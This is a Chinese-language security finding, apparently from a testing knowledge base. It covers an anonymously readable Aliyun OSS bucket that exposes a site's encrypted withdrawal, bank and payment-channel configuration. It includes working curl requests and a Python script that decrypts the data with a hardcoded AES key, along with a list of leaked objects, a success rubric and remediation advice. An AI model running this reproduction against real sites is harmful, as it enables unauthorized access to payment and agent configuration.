# siteCode 桶零凭据泄露后台静态配置：出款账户校验规则 359 条 + 银行清单 251 条 + 真实充值渠道 ID

实例：siteCode 2958，桶 `https://<bucket>-2958-ppp.oss-accelerate.aliyuncs.com`
来源：task#246 / finding_id=3348（verified / confirmed / medium）
机制同族：kb#1119（siteCode 3723 / :7988 静态对象通道）；本条是**独立第二实例**，对象键与解出内容不同

## 1. 机理（一句话）

前端 `oss:{enable:true}` 会把 `/hall/api/**` 的配置**密文**物化到站点自有 OSS 桶的同一命名空间；
对象键 = API 路径 + `/currency/CNY/language/zh.json` 参数段。该路径是 OSS 对象语义，
**完全绕开动态 handler 的鉴权与业务门**。

## 2. 三步复现

```bash
B='https://<bucket>-<siteCode>-ppp.oss-accelerate.aliyuncs.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 阴性对照（排除桶级通配——必须先做）
curl -sk --noproxy '*' -A "$UA" "$B/hall/api/zzqRnd999/default.json" -D - -o /dev/null
#   期望 404 / 310B / text/html / 固定 ETag（SPA 回落），不是 200

# ② 主目标对象
curl -sk --noproxy '*' -A "$UA" \
  "$B/hall/api/finance/certify/withdrawSettingV3/currency/CNY/language/zh.json" \
  -D hdr.txt -o body.bin -w '%{http_code} %{size_download}\n'
#   实测：200 / 191576B / Content-Type: application/json / Server: AliyunOSS（纯 base64 密文）

# ③ 解密（前端硬编码 pig4cloud 默认密钥）
python3 - <<'PY'
import base64, json
from Crypto.Cipher import AES
raw = open('body.bin','rb').read()
pt  = AES.new(b"thanks,pig4cloud", AES.MODE_ECB).decrypt(base64.b64decode(raw))
p   = pt[-1]; assert pt[-p:] == bytes([p])*p          # PKCS7 严格校验
d   = json.loads(pt[:-p])
print(d['siteCode'], list(d['data'].keys()))
print(len(d['data']['bankInfo']), len(d['data']['withdrawAccountValidationRule']))
PY
#   实测：siteCode="2958"，data 键 = [bankInfo, bankInfoV2, betTaskDisplayToggle,
#        showWithdrawAccountSwitch, withdrawAccountValidationRule]
#   bankInfo 251 条 / withdrawAccountValidationRule 359 条（明文 177733B）
```

## 3. 同批可读的其余配置叶（全部零凭据）

| 对象键 | 大小 | 内容 |
|---|---|---|
| `/hall/api/finance/pay/payTypeSetting/default.json` | 5164B | 真实充值渠道 `payTypeId/paymentId`：750187 数字人民币、1050187 提现转充值、600189 QQ充值、840187 ABPAY、630187 各类钱包、600187 钱能钱包 |
| `/hall/api/agent/promote/config/index/default.json` | 2112B | 20 级代理佣金门槛（LV1=0 → LV20=800000000） |
| `/hall/api/agent/promote/config/sensitiveData/default.json` | 11736B | 代理后台 100+ 字段开关 |
| `/hall/api/agent/promote/getCreateAccountConfig/default.json` | 320B | batchCreateAgent/Direct/Member=2、registerValidateMode=5、register_action_check=0、show_email/phone/real_name=0 |
| `/hall/api/backstage/customer/getactivetrans/language/zh.json` | 130496B | 40 条活动模板（doT 语法） |
| `/hall/api/finance/payTypeV5/default.json` | 472B | `signKey` 与 `sign_key` 同值 |
| `/hall/api/lobby/webapi/optimizationV2/site/config/language/zh.json` | 16108B | `brandLogoUse.findUs.backDomain` = 裸 IP:端口（第二路印证源站） |

## 4. 解出的真值样例

```json
// withdrawAccountValidationRule（出款 DTO 权威字典）
{"accountErrText":"银行卡号必须10~16位数字","accountMaxLength":16,"accountMinLength":10,
 "accountRegexp":"^\\d{10,16}$","accountSubType":64,"accountType":1,"keyType":1}
// bankInfo
{"Img":"https://<bucket>/siteadmin/bank/CH_GSYH.png","Name":"工商银行","en":"ICBC"}
```
⇒ 补上了「出款账户类型 ↔ 校验正则」与「真实渠道 ID 序列」两块拼图。

## 5. 判据（三态分离，缺一不可）

| 响应 | 语义 |
|---|---|
| 200 + 可解密 `code:1` + PKCS7 严格 | **成立**：OSS 静态对象匿名可读 |
| 404 / 310B / 固定 ETag | 对象键错（漏了 `/currency/CNY/language/zh` 参数段）或对象不存在 |
| 403 / AccessDenied（XML） | 桶 ACL 拒绝（本实例未触发；S3 侧 403/243B） |
| 200 但解不开（unpad 失败） | 打到的是动态 handler 的 chipher 信道，不是本条静态路径 |

## 6. 失败常见原因

1. **漏参数段**：`.../withdrawSettingV3.json` 恒 404；必须 `/currency/CNY/language/zh.json`
2. **把 `?v=` 当对象键**：只是缓存击穿参数，去掉仍 200 同 ETag
3. **用 POST**：OSS 对象只接受 GET/HEAD → 405 `MethodNotAllowed`
4. **跳过阴性对照**：不先打随机键，无法排除「桶级通配伪造 200」

## 7. 影响边界（如实）

- 在 72 个已解密件中检索 `accessKey/AccessKeyId/secretKey/LTAI/AKIA/jdbc:/mysql://redis://password`
  → **未发现云凭据、数据库连接串或后台账号口令**；不含用户个人数据 ⇒ 定 medium
- 但含：出款账户校验规则全量、银行清单、真实充值渠道 ID、代理佣金门槛、活动模板、
  `signKey`（与既有 signKey 泄露结论逐字节一致）⇒ 可与签名类漏洞叠加构造充值/回调链路
- 未据这些规则构造绑卡/提现请求，未调用任何写接口，未触碰用户数据

## 8. 修复

- 桶策略禁止匿名 GetObject；对象命名不要用 `<bucket>-<siteCode>-ppp` 这种可枚举规则
- 业务配置密文不要物化到 CDN/OSS 的同一命名空间；静态对象与 API 路径在边缘层分离
- 前端不要硬编码可解密的对称密钥（等于没有加密）